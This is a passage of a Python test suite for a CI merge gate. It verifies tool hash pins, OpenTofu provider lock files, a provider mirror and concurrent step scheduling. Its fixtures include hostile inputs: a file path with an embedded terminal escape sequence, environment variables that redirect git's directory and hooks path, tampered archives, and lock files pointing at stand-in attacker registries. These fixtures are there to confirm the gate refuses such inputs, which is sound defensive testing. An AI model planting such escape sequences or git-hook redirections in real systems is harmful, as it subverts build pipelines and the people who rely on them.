    """--check-tools on a synthetic tool set: matching files pass; any tampering, link or writable file fails."""
    tools = tmp / "tools"
    table, payload = make_tool_tree(tools)
    uid = os.getuid()
    assert M.check_tools(tools, table, uid) == []
    (tools / "bin/zipped").write_bytes(b"tampered")
    assert any("zipped" in p for p in M.check_tools(tools, table, uid))
    (tools / "bin/zipped").write_bytes(payload["zipped"])
    (tools / "py/lib/x.py").write_bytes(b"x = 2\n")
    assert any("x.py" in p for p in M.check_tools(tools, table, uid))
    (tools / "py/lib/x.py").write_bytes(b"x = 1\n")
    (tools / "bin/raw").chmod(0o664)
    assert any("not group/other-writable" in p for p in M.check_tools(tools, table, uid))
    (tools / "bin/raw").chmod(0o644)
    (tools / "bin/raw").unlink()
    (tools / "bin/raw").symlink_to(tools / "archives/raw")
    assert any("raw" in p for p in M.check_tools(tools, table, uid))
    (tools / "bin/raw").unlink()
    (tools / "bin/raw").write_bytes(payload["raw"])
    (tools / "bin/raw").chmod(0o644)
    assert M.check_tools(tools, table, uid) == []
    assert any("uid 0" in p for p in M.check_tools(tools, table, 0)) or uid == 0, "root ownership is required by default"
    (tools / "archives/raw").write_bytes(b"other release")
    assert any("pinned sha256" in p for p in M.check_tools(tools, table, uid))
    # The real pins: the CLI refuses a directory without them before anything else.
    result = run([sys.executable, str(STEPS), "--check-tools", str(tmp / "nowhere")], tmp, os.environ, check=False)
    assert result.returncode == 1 and "TOOL" in result.stderr


def lock_text(source, version, zh, h1=("h1:K8NuSgN6Yz3bm72phs75M4x46pQru2L+gSUs8mncCxM=",)):
    hashes = "".join(f'    "{h}",\n' for h in (*h1, *(f"zh:{z}" for z in zh)))
    return (f'# This file is maintained automatically by "tofu init".\n\nprovider "{source}" {{\n'
            f'  version     = "{version}"\n  constraints = "{version}"\n  hashes = [\n{hashes}  ]\n}}\n')


def check_providers(tmp: Path):
    """TASK-119: the lock files read as data, the mirror the role lays out, and every refusal naming the role."""
    # The repository's own lock files: one version of one provider on both registries, each with zh hashes. They are
    # read from a copy of the tracked files, never through the parser's git on this checkout: that git takes no global
    # configuration (so no safe.directory), and a CI job's checkout belongs to another uid than the job, which git
    # then refuses. The committed reading is exercised on the toy repositories of check_provider_roots.
    tracked = subprocess.run(["git", "-C", str(ROOT), "ls-files", "*.terraform.lock.hcl"], capture_output=True,
                             text=True, check=True).stdout.split()
    own = tmp / "own"
    for rel in tracked:
        (own / rel).parent.mkdir(parents=True, exist_ok=True)
        shutil.copyfile(ROOT / rel, own / rel)
    locks, problems = M.provider_locks(own)
    assert problems == [], problems
    assert tracked and sorted(f for e in locks.values() for f in e["files"]) == sorted(tracked), "every lock file, read once"
    assert {k[0] for k in locks} <= set(M.PROVIDER_HOSTS) and all(len(e["zh"]) >= 1 for e in locks.values())
    # The CLI's list (run over toy repositories in check_provider_roots: a gate's checkout has no refs/heads/main).
    listed = M.provider_entries(locks)
    assert {(e["host"], e["namespace"], e["type"], e["version"]) for e in listed} == set(locks)
    assert all(e["zip"] == M.provider_zip(e["type"], e["version"]) and e["platform"] == "linux_amd64"
               and e["path"] == f"{e['host']}/{e['namespace']}/{e['type']}/{e['zip']}" for e in listed)

    # A toy repository and the mirror as the role installs it (owned by this uid instead of root).
    repo, tools = tmp / "repo", tmp / "tools"
    archive_bytes = b"PK-the-registry-zip"
    digest = hashlib.sha256(archive_bytes).hexdigest()
    other = "0" * 64
    write_files(repo, {"stacks/a/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.112.0", [other, digest]),
                       "stacks/b/.terraform.lock.hcl": lock_text("registry.terraform.io/bpg/proxmox", "0.112.0", [digest]),
                       # Never read: the repository's own metadata.
                       ".git/x/.terraform.lock.hcl": lock_text("evil.example/x/y", "9.9.9", [other])})
    mirror = tools / M.PROVIDERS_DIR
    for host in M.PROVIDER_HOSTS:
        where = mirror / host / "bpg/proxmox"
        where.mkdir(parents=True)
        (where / M.provider_zip("proxmox", "0.112.0")).write_bytes(archive_bytes)
    (tools / M.PROVIDERS_CONFIG).write_text(M.providers_config(mirror))
    for path in [tools, *tools.rglob("*")]:
        path.chmod(0o755 if path.is_dir() else 0o644)
    uid = os.getuid()
    problems, served = M.check_providers(repo, tools, uid)
    assert problems == [] and len(served) == 2 and all(f"sha256:{digest}" in s for s in served), (problems, served)
    assert 'filesystem_mirror' in M.providers_config(mirror) and "direct" not in M.providers_config(mirror)
    assert any("uid 0" in p for p in M.check_providers(repo, tools, 0)[0]) or uid == 0, "root ownership by default"

    def refused(words, root=repo):
        problems = M.check_providers(root, tools, uid)[0]
        assert any(all(w in p for w in words) for p in problems), (words, problems)

    # Lock files tofu would read and this reader cannot vouch for are refused, never skipped (finding 4): under a dot
    # directory (a root there is still a root), a symlink, an indented or unclosed block; and one over 1 MB (finding 3).
    hidden = repo / "stacks/a/.terraform/x/.terraform.lock.hcl"
    write_files(repo, {"stacks/a/.terraform/x/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.112.0", [digest])})
    refused(["stacks/a/.terraform/x/.terraform.lock.hcl", "under a dot directory"])
    hidden.unlink()
    link = repo / "stacks/c/.terraform.lock.hcl"
    link.parent.mkdir()
    link.symlink_to(repo / "stacks/b/.terraform.lock.hcl")
    refused(["stacks/c/.terraform.lock.hcl", "symlink"])
    link.unlink()
    for name, text, words in (
            ("indented", "\n".join("  " + line if line else line for line in lock_text("registry.opentofu.org/bpg/proxmox", "0.112.0", [digest]).split("\n")), ["outside a provider block, not a comment"]),
            ("unclosed", 'provider "registry.opentofu.org/bpg/proxmox" {\n  version = "0.112.0"\n', ["never closed"]),
            ("large", "# " + "x" * (M.LOCK_MAX_BYTES + 1) + "\n", ["bytes, more than 1048576"])):
        write_files(repo, {f"stacks/{name}/.terraform.lock.hcl": text})
        refused([f"stacks/{name}/.terraform.lock.hcl", *words])
        (repo / f"stacks/{name}/.terraform.lock.hcl").unlink()
    # A few MB that never close a block: read in linear time (the old lazy pattern took hours on this).
    # A file just under the cap that opens one block and never closes it: every line is scanned, refused in time.
    pathological = tmp / "pathological"
    body = 'provider "a" {\n' + "  x\n" * ((M.LOCK_MAX_BYTES - 20) // 4)
    assert M.LOCK_MAX_BYTES - 8 < len(body) <= M.LOCK_MAX_BYTES
    write_files(pathological, {"s/.terraform.lock.hcl": body})
    started = time.monotonic()
    problems = M.provider_locks(pathological)[1]
    assert problems == ["s/.terraform.lock.hcl: a provider block this reader cannot read (provider 'a' is never closed)"], problems
    assert time.monotonic() - started < 2
    shutil.rmtree(pathological)
    assert M.check_providers(repo, tools, uid)[0] == []

    # The mirror's own files: a symlinked archive, a symlinked or writable configuration, a writable directory (finding 6).
    zip_b = mirror / "registry.terraform.io/bpg/proxmox" / M.provider_zip("proxmox", "0.112.0")
    real_zip = tmp / "elsewhere.zip"
    zip_b.rename(real_zip)
    zip_b.symlink_to(real_zip)
    refused(["registry.terraform.io/bpg/proxmox 0.112.0", "is not in the gate's provider mirror"])
    zip_b.unlink()
    real_zip.rename(zip_b)
    config = tools / M.PROVIDERS_CONFIG
    real_config = tmp / "elsewhere.tfrc"
    real_config.write_text(config.read_text())
    config.unlink()
    config.symlink_to(real_config)
    refused(["missing", M.PROVIDERS_APPLY])
    config.unlink()
    config.write_text(real_config.read_text())
    config.chmod(0o666)
    refused([str(config), "not group/other-writable"])
    config.chmod(0o644)
    namespace_dir = mirror / "registry.opentofu.org/bpg"
    namespace_dir.chmod(0o777)
    refused([str(namespace_dir), "not group/other-writable"])
    namespace_dir.chmod(0o755)
    assert M.check_providers(repo, tools, uid)[0] == []
    # Candidate paths reach the unit's output without control characters (finding 7).
    escape = repo / "stacks/esc\x1b[2Jape/.terraform.lock.hcl"
    write_files(repo, {escape.relative_to(repo): lock_text("registry.opentofu.org/bpg/proxmox", "0.113.0", [digest])})
    result = run([sys.executable, "-I", "-B", str(STEPS), "--check-providers", str(repo), str(tools)], tmp, os.environ, check=False)
    assert result.returncode == 1 and "stacks/esc[2Jape" in result.stderr and "\x1b" not in result.stderr + result.stdout, result.stderr
    shutil.rmtree(escape.parent)

    # A version bump in one lock file (Renovate): refused before any step, naming the role's command.
    bumped = repo / "stacks/b/.terraform.lock.hcl"
    bumped.write_text(lock_text("registry.terraform.io/bpg/proxmox", "0.113.0", [digest]))
    refused(["registry.terraform.io/bpg/proxmox 0.113.0", "stacks/b/.terraform.lock.hcl", "is not in the gate's provider mirror",
             M.PROVIDERS_APPLY])
    bumped.write_text(lock_text("registry.terraform.io/bpg/proxmox", "0.112.0", [digest]))
    # A tampered zip in the mirror, or a lock file that names other bytes.
    zip_a = mirror / "registry.opentofu.org/bpg/proxmox" / M.provider_zip("proxmox", "0.112.0")
    zip_a.write_bytes(b"tampered")
    refused(["matches none of the zh: hashes", M.PROVIDERS_APPLY])
    zip_a.write_bytes(archive_bytes)
    zip_a.chmod(0o664)
    refused(["not group/other-writable"])
    zip_a.chmod(0o644)
    # A configuration that is not exactly the role's (another mirror, a `direct` block), or none.
    config = tools / M.PROVIDERS_CONFIG
    config.write_text(M.providers_config(mirror).replace("  filesystem_mirror", "  direct {}\n  filesystem_mirror"))
    refused(["is not the configuration the gate expects"])
    config.unlink()
    refused(["missing", M.PROVIDERS_APPLY])
    config.write_text(M.providers_config(mirror))
    config.chmod(0o644)
    assert M.check_providers(repo, tools, uid)[0] == []
    # What the reader refuses: another registry, an odd name or version, no zh hash, a block it cannot read.
    for text, words in ((lock_text("evil.example/bpg/proxmox", "0.112.0", [digest]), ["is not on registry.opentofu.org"]),
                        (lock_text("registry.opentofu.org/bpg/../x", "0.112.0", [digest]), ["is not on"]),
                        (lock_text("registry.opentofu.org/bpg/proxmox", "0.112.0-rc1", [digest]), ["MAJOR.MINOR.PATCH"]),
                        (lock_text("registry.opentofu.org/bpg/proxmox", "0.112.0", []), ["no zh: hash"]),
                        ('provider "registry.opentofu.org/bpg/proxmox" { version = "0.112.0" }\n', ["cannot read"])):
        odd = tmp / "odd"
        write_files(odd, {"s/.terraform.lock.hcl": text})
        assert any(all(w in p for w in words) for p in M.provider_locks(odd)[1]), (text, M.provider_locks(odd)[1])
        refused(words, odd)
        result = run([sys.executable, "-I", "-B", str(STEPS), "--provider-locks", str(odd)], tmp, os.environ, check=False)
        assert result.returncode == 1 and "PROVIDER" in result.stderr and result.stdout == ""
        shutil.rmtree(odd)
    check_provider_roots(tmp)
    # The CLI: one line per provider served; a missing mirror fails naming the command.
    result = run([sys.executable, "-I", "-B", str(STEPS), "--check-providers", str(repo), str(tmp / "nowhere")], tmp,
                 os.environ, check=False)
    assert result.returncode == 1 and M.PROVIDERS_APPLY in result.stderr


def check_provider_roots(tmp: Path):
    """The role's list (review rounds 1 to 3): main is refs/heads/main of the first root, whatever is checked out;
    candidates are read at HEAD and may add only versions of main's providers (or one --allow-provider names), at most
    MAX_NEW_VERSIONS per provider over all of them; main's zh: alone decides for main's versions; git runs isolated;
    any refusal fails before a download."""
    env = toy_env(tmp)
    zh, other_zh = ["1" * 64], ["2" * 64]
    main, cand, cand2 = tmp / "roots-main", tmp / "roots-cand", tmp / "roots-cand2"
    for repo in (main, cand, cand2):
        repo.mkdir()
        git(repo, env, "init", "-q")
    write_files(main, {"s/a/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.112.0", zh),
                       "s/b/.terraform.lock.hcl": lock_text("registry.terraform.io/hashicorp/null", "3.2.0", zh)})
    main_commit = commit_all(main, env, "main")
    expected = [("registry.opentofu.org", "bpg", "proxmox", "0.112.0"), ("registry.terraform.io", "hashicorp", "null", "3.2.0")]
    # What is not committed on main changes nothing: an untracked lock file, a modified one; nor does the branch the
    # checkout has out (a candidate's, with its own lock files): main is refs/heads/main.
    write_files(main, {"s/c/.terraform.lock.hcl": lock_text("registry.terraform.io/attacker/proxmox", "1.0.0", zh),
                       "s/a/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.999.0", zh)})
    found, problems, commit = M.provider_list(main)
    assert problems == [] and sorted(found) == expected and commit == main_commit, (found, problems)
    git(main, env, "checkout", "-q", "-b", "candidate")
    commit_all(main, env, "a candidate's lock files on the checked-out branch")
    found, problems, commit = M.provider_list(main)
    assert problems == [] and sorted(found) == expected and commit == main_commit, "HEAD is not main"
    # An inherited GIT_DIR (or object directory, or configuration) does not point the parser's git elsewhere.
    hostile = dict(os.environ, GIT_DIR=str(cand / ".git"), GIT_OBJECT_DIRECTORY=str(cand / ".git/objects"),
                   GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="core.hooksPath", GIT_CONFIG_VALUE_0=str(tmp / "hooks"))
    write_files(cand, {"s/x/.terraform.lock.hcl": lock_text("registry.terraform.io/attacker/x", "1.0.0", zh)})
    commit_all(cand, env, "elsewhere")
    saved = dict(os.environ)
    try:
        os.environ.update(hostile)
        found, problems, commit = M.provider_list(main)
    finally:
        os.environ.clear()
        os.environ.update(saved)
    assert problems == [] and sorted(found) == expected and commit == main_commit, (found, problems)
    git(main, env, "checkout", "-q", "main")
    assert not list((main / "s").rglob("c")) and sorted(M.provider_list(main)[0]) == expected

    def candidate(files, repo=cand, roots=None, **options):
        for old in repo.rglob(M._LOCK_NAME):
            old.unlink()
        write_files(repo, files)
        commit_all(repo, env, "candidate")
        return M.provider_list(main, roots or [repo], **options)[:2]

    # A bump of a provider main names: allowed, up to two new versions per provider.
    found, problems = candidate({"s/a/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.113.0", zh),
                                 "s/d/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.114.0", zh)})
    assert problems == [] and ("registry.opentofu.org", "bpg", "proxmox", "0.113.0") in found and len(found) == 4, problems
    assert found[("registry.opentofu.org", "bpg", "proxmox", "0.113.0")]["files"] == [f"{cand}/s/a/.terraform.lock.hcl"]
    # For a version main names, main's zh: alone decides; a candidate's hashes count for the versions it adds.
    found, problems = candidate({"s/a/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.112.0", other_zh),
                                 "s/d/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.113.0", other_zh)})
    assert problems == [] and found[("registry.opentofu.org", "bpg", "proxmox", "0.112.0")]["zh"] == zh, found
    assert found[("registry.opentofu.org", "bpg", "proxmox", "0.113.0")]["zh"] == other_zh
    # A provider main does not name (the same type under another namespace, or on the other registry): refused.
    for source in ("registry.terraform.io/attacker/proxmox", "registry.terraform.io/bpg/proxmox"):
        problems = candidate({"s/a/.terraform.lock.hcl": lock_text(source, "0.112.0", zh)})[1]
        assert any(f"{cand}/s/a/.terraform.lock.hcl" in p and "does not name" in p for p in problems), (source, problems)
    # --allow-provider admits exactly the named provider, under the same cap; the rest of that tree stays bound by main.
    new = ("registry.terraform.io", "hashicorp", "random")
    files = {"s/a/.terraform.lock.hcl": lock_text("registry.terraform.io/hashicorp/random", "3.6.0", zh),
             "s/b/.terraform.lock.hcl": lock_text("registry.terraform.io/attacker/proxmox", "1.0.0", zh)}
    found, problems = candidate(files, allow=[new])
    assert (*new, "3.6.0") in found and len(problems) == 1 and "attacker/proxmox" in problems[0], problems
    found, problems = candidate({f"s/{n}/.terraform.lock.hcl": lock_text("registry.terraform.io/hashicorp/random", f"3.{n}.0", zh)
                                 for n in range(3)}, allow=[new])
    assert len(problems) == 1 and "more than 2 new versions of registry.terraform.io/hashicorp/random" in problems[0], problems
    # Too many versions of one provider, in one root or over several: the cap counts per provider over all of them.
    problems = candidate({f"s/{n}/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", f"0.12{n}.0", zh)
                          for n in range(5)})[1]
    assert len(problems) == 3 and all("more than 2 new versions of registry.opentofu.org/bpg/proxmox" in p for p in problems), problems
    candidate({"s/a/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.130.0", zh),
               "s/b/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.131.0", zh)})
    problems = candidate({"s/a/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.132.0", zh)},
                         repo=cand2, roots=[cand, cand2])[1]
    assert len(problems) == 1 and "0.132.0" in problems[0] and "over every root other than main" in problems[0], problems
    # The CLI fails before printing a list (the role downloads nothing), with the cap and the allowance set by the
    # role's variables; it names main's commit.
    candidate({f"s/{n}/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", f"0.12{n}.0", zh) for n in range(5)})
    result = run([sys.executable, "-I", "-B", str(STEPS), "--provider-locks", str(main), str(cand)], tmp, env, check=False)
    assert result.returncode == 1 and result.stdout == "" and "more than 2 new versions" in result.stderr
    assert f"main is {main_commit} (refs/heads/main of {main})" in result.stderr
    result = run([sys.executable, "-I", "-B", str(STEPS), "--provider-locks", str(main), str(cand), "--max-new-versions", "5"],
                 tmp, env, check=False)
    assert result.returncode == 0 and len(json.loads(result.stdout)) == 7, result.stderr
    candidate(files)
    result = run([sys.executable, "-I", "-B", str(STEPS), "--provider-locks", str(main), str(cand),
                  "--allow-provider=registry.terraform.io/hashicorp/random"], tmp, env, check=False)
    assert result.returncode == 1 and "attacker/proxmox" in result.stderr and "random" not in result.stderr.split("allowed beyond it")[0]
    for wrong in ("hashicorp/random", "evil.example/x/y", "registry.terraform.io/x/../y"):
        result = run([sys.executable, "-I", "-B", str(STEPS), "--provider-locks", str(main), f"--allow-provider={wrong}"],
                     tmp, env, check=False)
        assert result.returncode == 2 and result.stdout == "", wrong
    result = run([sys.executable, "-I", "-B", str(STEPS), "--provider-locks", str(tmp / "not-a-repository")], tmp, env, check=False)
    assert result.returncode == 1 and result.stdout == "" and "cannot be read" in result.stderr


# ── 3. the gate on a toy repository ───────────────────────────────────────────────────────────────────────────
TOY_VALIDATE = """\
name: Validate
on:
  push:
    branches: [main]
jobs:
  validate:
    runs-on: homelab-iac
    env:
      GREETING: hello
      MARKS: {marks}
    steps:
      - name: Check out repository
        uses: https://code.forgejo.org/actions/checkout@v6.0.0
        with:
          persist-credentials: false
          fetch-depth: 0
      - name: Rebuild controller environment
        run: echo rebuild >> "$MARKS/order"
      - name: environment and clean checkout
        env:
          STEP_ONLY: "yes"
        run: |
          set -euo pipefail
          test "$GREETING" = hello && test "$STEP_ONLY" = yes
          test ! -e untracked.txt
          if [ -s "$MARKS/expected" ]; then test "$(git rev-parse HEAD)" = "$(cat "$MARKS/expected")"; fi
          echo second >> "$MARKS/order"
      - name: {breaks}
        run: |
          echo context-line
          {body}
      - name: after
        run: echo after >> "$MARKS/order"
"""
TOY_DOCS = """\
name: Documentation validation
on:
  push:
    branches: [main]
jobs:
  check:
    runs-on: homelab-iac
    steps:
      - name: Check out repository
        uses: https://code.forgejo.org/actions/checkout@v6.0.0
        with:
          persist-credentials: false
          fetch-depth: 0
      - name: docs
        run: echo docs >> "{marks}/order"
"""
# docs-maps writes docs/hubs/map.md from the feature files: committed in step, it changes nothing.
TOY_MAKEFILE = "docs-maps:\n\t@mkdir -p docs/hubs; ls feature-*.txt > docs/hubs/map.md\n"
# A toy agent harness with the interface the gate and lead-integrate.sh use: `docs index` writes
# docs/knowledge-map.md from the feature files (and stray.txt when stray-request.txt exists); generated_paths names
# what it may create. MARK says whose copy it is.
TOY_HARNESS = {
    "tools/agent-harness/harness/__init__.py": "",
    "tools/agent-harness/harness/MARK": "main\n",
    "tools/agent-harness/harness/core/__init__.py": "",
    "tools/agent-harness/harness/core/config.py": "def load(root):\n    return root\n",
    "tools/agent-harness/harness/hooks.py":
        "def generated_paths(config):\n    return ['docs/knowledge-map.md', 'docs/dashboard.md']\n",
    "tools/agent-harness/harness/cli.py": textwrap.dedent("""\
        from pathlib import Path


        def main(argv=None):
            if argv != ["docs", "index"]:
                return 2
            root = Path.cwd()
            text = "".join(p.name + "\\n" for p in sorted(root.glob("feature-*.txt")))
            (root / "docs").mkdir(exist_ok=True)
            target = root / "docs/knowledge-map.md"
            if not target.exists() or target.read_text() != text:
                target.write_text(text)
            if (root / "stray-request.txt").exists():
                (root / "stray.txt").write_text("stray\\n")
            return 0
        """),
    "harness.yaml": "paths:\n  docs: docs\n  knowledge_map: docs/knowledge-map.md\ndocuments:\n  llms_txt: false\n",
    "scripts/docs-maps.py": 'PAGES = ["docs/home.md", "docs/hubs"]\n',
    "feature-0.txt": "base\n", "docs/knowledge-map.md": "feature-0.txt\n", "docs/dashboard.md": "dashboard\n",
}


def toy_gate_files(marks: Path, breaks="third", body='echo third >> "$MARKS/order"'):
    return TOY_HARNESS | {
        "scripts/merge-gate.sh": GATE.read_text(), "scripts/merge-gate-steps.py": STEPS.read_text(),
        ".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks=breaks, body=body),
        ".forgejo/workflows/harness-docs-validate.yml": TOY_DOCS.format(marks=marks),
        "Makefile": TOY_MAKEFILE, "docs/hubs/map.md": "feature-0.txt\n",
    }


CONCURRENT_VALIDATE = """\
name: Validate
on:
  push:
    branches: [main]
jobs:
  validate:
    runs-on: homelab-iac
    env:
      MARKS: {marks}
    steps:
      - name: Check out repository
        uses: https://code.forgejo.org/actions/checkout@v6.0.0
        with:
          persist-credentials: false
          fetch-depth: 0
      - name: Rebuild controller environment
        run: echo rebuild >> "$MARKS/order"
{middle}
      - name: after
        run: echo "after $(date +%s.%N)" >> "$MARKS/times"
"""
# Each check target records when it starts and ends (and its shell's pid): `make NAME-check`, a concurrent line.
CONCURRENT_MAKEFILE = TOY_MAKEFILE + """\
%-check:
\t@echo "start $* $$(date +%s.%N) $$$$" >> "$(MARKS)/times"; sleep $(or $(SLEEP_$*),1); \\
\t  case "$*" in fail*) echo "exit $*" >> "$(MARKS)/times"; exit 3 ;; esac; echo "end $* $$(date +%s.%N)" >> "$(MARKS)/times"
# A check whose child ignores TERM (and records its pid): only KILL to its process group ends it.
stubborn-check:
\t@sh -c 'trap "" TERM; sleep 120 & echo $$! > "$(MARKS)/stubborn.pid"; wait'
"""


def concurrent_steps(*names):
    return "\n".join(f"      - name: {n}\n        env:\n          SLEEP_{n}: '{s}'\n        run: make {n}-check"
                     for n, s in names)


def intervals(marks):
    starts, ends, pids = {}, {}, {}
    for line in (marks / "times").read_text().splitlines():
        kind, *rest = line.split()
        if kind == "start":
            starts[rest[0]], pids[rest[0]] = float(rest[1]), int(rest[2])
        elif kind == "end":
            ends[rest[0]] = float(rest[1])
        elif kind == "exit":
            continue
        else:
            ends["after"] = starts["after"] = float(rest[0])
    return starts, ends, pids


def check_gate_concurrency(tmp: Path):
    """TASK-112: concurrent steps overlap, at most MERGE_GATE_JOBS at a time; barriers wait for everything before them;
    results print in the plan's order; a failure stops the steps still running and names every step that did not finish."""
    env = toy_env(tmp)
    marks = tmp / "marks"
    marks.mkdir()
    repo = tmp / "toy-concurrent"
    files = toy_gate_files(marks) | {"Makefile": CONCURRENT_MAKEFILE, ".forgejo/workflows/validate.yml": CONCURRENT_VALIDATE.format(
        marks=marks, middle=concurrent_steps(("a", "1.5"), ("b", "0.2"), ("c", "1.5"), ("d", "0.2")))}
    write_files(repo, files)
    git(repo, env, "init", "-q")
    sha = commit_all(repo, env, "toy: four concurrent checks")
    gate = repo / "scripts/merge-gate.sh"
    plan = run([sys.executable, str(repo / "scripts/merge-gate-steps.py"), "--root", str(repo), "--list"], repo, env).stdout
    assert plan.count("[concurrent]") == 4 and "Rebuild controller environment  [" not in plan, plan

    result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS="2"), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 0 and f"merge-gate: PASS sha={sha} " in out and " ran=7 skipped=2 " in out, out
    assert "merge-gate: jobs 2 (concurrent steps: 4;" in out, out
    # Printed in the plan's order whatever the order they ended in (b and d end before a and c).
    order = [int(m) for m in re.findall(r"^merge-gate: (?:ok  |skip) +(\d+)/", out, re.M)]
    assert order == sorted(order) and len(order) == 10, out
    starts, ends, _ = intervals(marks)
    assert set(starts) == {"a", "b", "c", "d", "after"} and set(ends) >= {"a", "b", "c", "d"}, starts
    assert starts["b"] < ends["a"] and starts["a"] < ends["b"], "a and b overlap"
    running = max(sum(starts[n] <= t < ends[n] for n in "abcd") for t in (starts[n] for n in "abcd"))
    assert running == 2, f"at most MERGE_GATE_JOBS at once, and that many: {running}"
    assert starts["after"] >= max(ends[n] for n in "abcd"), "a barrier starts after every step before it"
    timing = re.search(r"^merge-gate: timing steps=([0-9.]+)s summed=([0-9.]+)s jobs=2 concurrent=4 "
                       r"(memory_high=\d+ memory_max=\d+|memory_events=unavailable)$", out, re.M)
    assert timing, out  # its seconds are not compared: this test itself runs inside a loaded gate
    assert out.index("merge-gate: timing ") < out.index("merge-gate: PASS "), "nothing of the gate's after the result"

    # A barrier between concurrent steps: it starts after the concurrent step before it has ended, and the concurrent
    # steps after it start when it has ended (and overlap with each other again). Order and overlap, never seconds.
    (marks / "times").unlink()
    barrier_step = ('      - name: mid\n        run: |\n'
                    '          echo "start mid $(date +%s.%N) $$" >> "$MARKS/times"\n          sleep 0.5\n'
                    '          echo "end mid $(date +%s.%N)" >> "$MARKS/times"')
    write_files(repo, {".forgejo/workflows/validate.yml": CONCURRENT_VALIDATE.format(
        marks=marks, middle="\n".join((concurrent_steps(("a", "1"), ("b", "0.2")), barrier_step,
                                       concurrent_steps(("c", "1"), ("d", "1")))))})
    commit_all(repo, env, "toy: a barrier between concurrent checks")
    result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS="4"), check=False)
    assert result.returncode == 0, result.stdout + result.stderr
    starts, ends, _ = intervals(marks)
    assert starts["mid"] >= max(ends["a"], ends["b"]), "a barrier waits for every concurrent step before it"
    assert min(starts["c"], starts["d"]) >= ends["mid"], "concurrent steps after a barrier wait for it"
    assert starts["c"] < ends["d"] and starts["d"] < ends["c"], "and overlap with each other again"
    write_files(repo, {".forgejo/workflows/validate.yml": CONCURRENT_VALIDATE.format(
        marks=marks, middle=concurrent_steps(("a", "1.5"), ("b", "0.2"), ("c", "1.5"), ("d", "0.2")))})
    commit_all(repo, env, "toy: four concurrent checks again")

    # memory.events of the gate's own cgroup (path from /proc/self/cgroup): its high and max counters, or unavailable.
    cgroup = Path((Path("/proc/self/cgroup").read_text().split("0::", 1) + [""])[1].strip().lstrip("/"))
    fake_root = tmp / "cgroup-root"
    (fake_root / cgroup).mkdir(parents=True)
    (fake_root / cgroup / "memory.events").write_text("low 0\nhigh 7\nmax 2\noom 0\noom_kill 0\n")
    for root, expected in ((fake_root, "memory_high=7 memory_max=2"), (tmp / "no-cgroup", "memory_events=unavailable")):
        result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS="2", MERGE_GATE_CGROUP_ROOT=str(root)),
                     check=False)
        assert result.returncode == 0 and re.search(rf"^merge-gate: timing .* concurrent=4 {expected}$", result.stdout, re.M), \
            result.stdout

    # MERGE_GATE_JOBS=1: every step alone, in order, as before.
    (marks / "times").unlink()
    result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS="1"), check=False)
    assert result.returncode == 0, result.stdout + result.stderr
    starts, ends, _ = intervals(marks)
    assert ends["a"] <= starts["b"] and ends["b"] <= starts["c"] and ends["c"] <= starts["d"], (starts, ends)
    for bad in ("0", "x", "100", "-1"):
        result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS=bad), check=False)
        assert result.returncode == 2 and "MERGE_GATE_JOBS must be a number from 1 to 99" in result.stderr, bad
    for bad in ("x", "-1", "1.5", "1000"):
        result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_STOP_GRACE=bad), check=False)
        assert result.returncode == 2 and "MERGE_GATE_STOP_GRACE must be a number of seconds" in result.stderr, bad

    # A failure in a concurrent group: reported with its step's name; the slow neighbour is stopped (its whole process
    # group: its shell never reaches its end), the rest are named as not started; exit 1, the work directory kept.
    (marks / "times").unlink()
    write_files(repo, {".forgejo/workflows/validate.yml": CONCURRENT_VALIDATE.format(
        marks=marks, middle=concurrent_steps(("slow", "30"), ("fail", "0.3"), ("later", "0.1")))})
    commit_all(repo, env, "toy: a failure beside a slow check")
    result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS="3", MERGE_GATE_STOP_GRACE="2"),
                 check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1, out  # stopped, not waited for: "slow" never reaches its end (below)
    assert re.search(r"^merge-gate: FAIL step 5/\d+ validate\.yml: fail \(exit 2, [0-9.]+s\)$", out, re.M), out
    assert re.search(r"^merge-gate: cancel  4/\d+ validate\.yml: slow \(stopped after [0-9.]+s: step 5 failed\)$", out, re.M), out
    assert re.search(r"^merge-gate: cancel  7/\d+ validate\.yml: after \(not started: step 5 failed\)$", out, re.M), out
    assert re.search(r"^merge-gate: cancel  9/\d+ harness-docs-validate\.yml: docs \(not started: step 5 failed\)$", out, re.M), out
    assert "PASS" not in out and "NOT validated; work directory kept" in out, out
    later = re.search(r"^merge-gate: (ok  |cancel)  6/\d+ validate\.yml: later ", out, re.M)
    assert later, "the third concurrent step either finished or is named"
    starts, ends, pids = intervals(marks)
    assert "slow" not in ends and "after" not in starts, (starts, ends)
    with contextlib.suppress(ProcessLookupError):
        os.kill(pids["slow"], 0)
        raise AssertionError("the stopped step's shell still runs")
    assert out.index("merge-gate: FAIL step 5/") < out.index("merge-gate: cancel  7/"), "the plan's order"
    for kept in tmp.glob("merge-gate.*"):
        shutil.rmtree(kept)


def gone(pid):
    """True when no process has this pid (a zombie of ours counts as gone)."""
    try:
        state = Path(f"/proc/{pid}/stat").read_text().rsplit(")", 1)[1].split()[0]
    except (FileNotFoundError, ProcessLookupError):
        return True
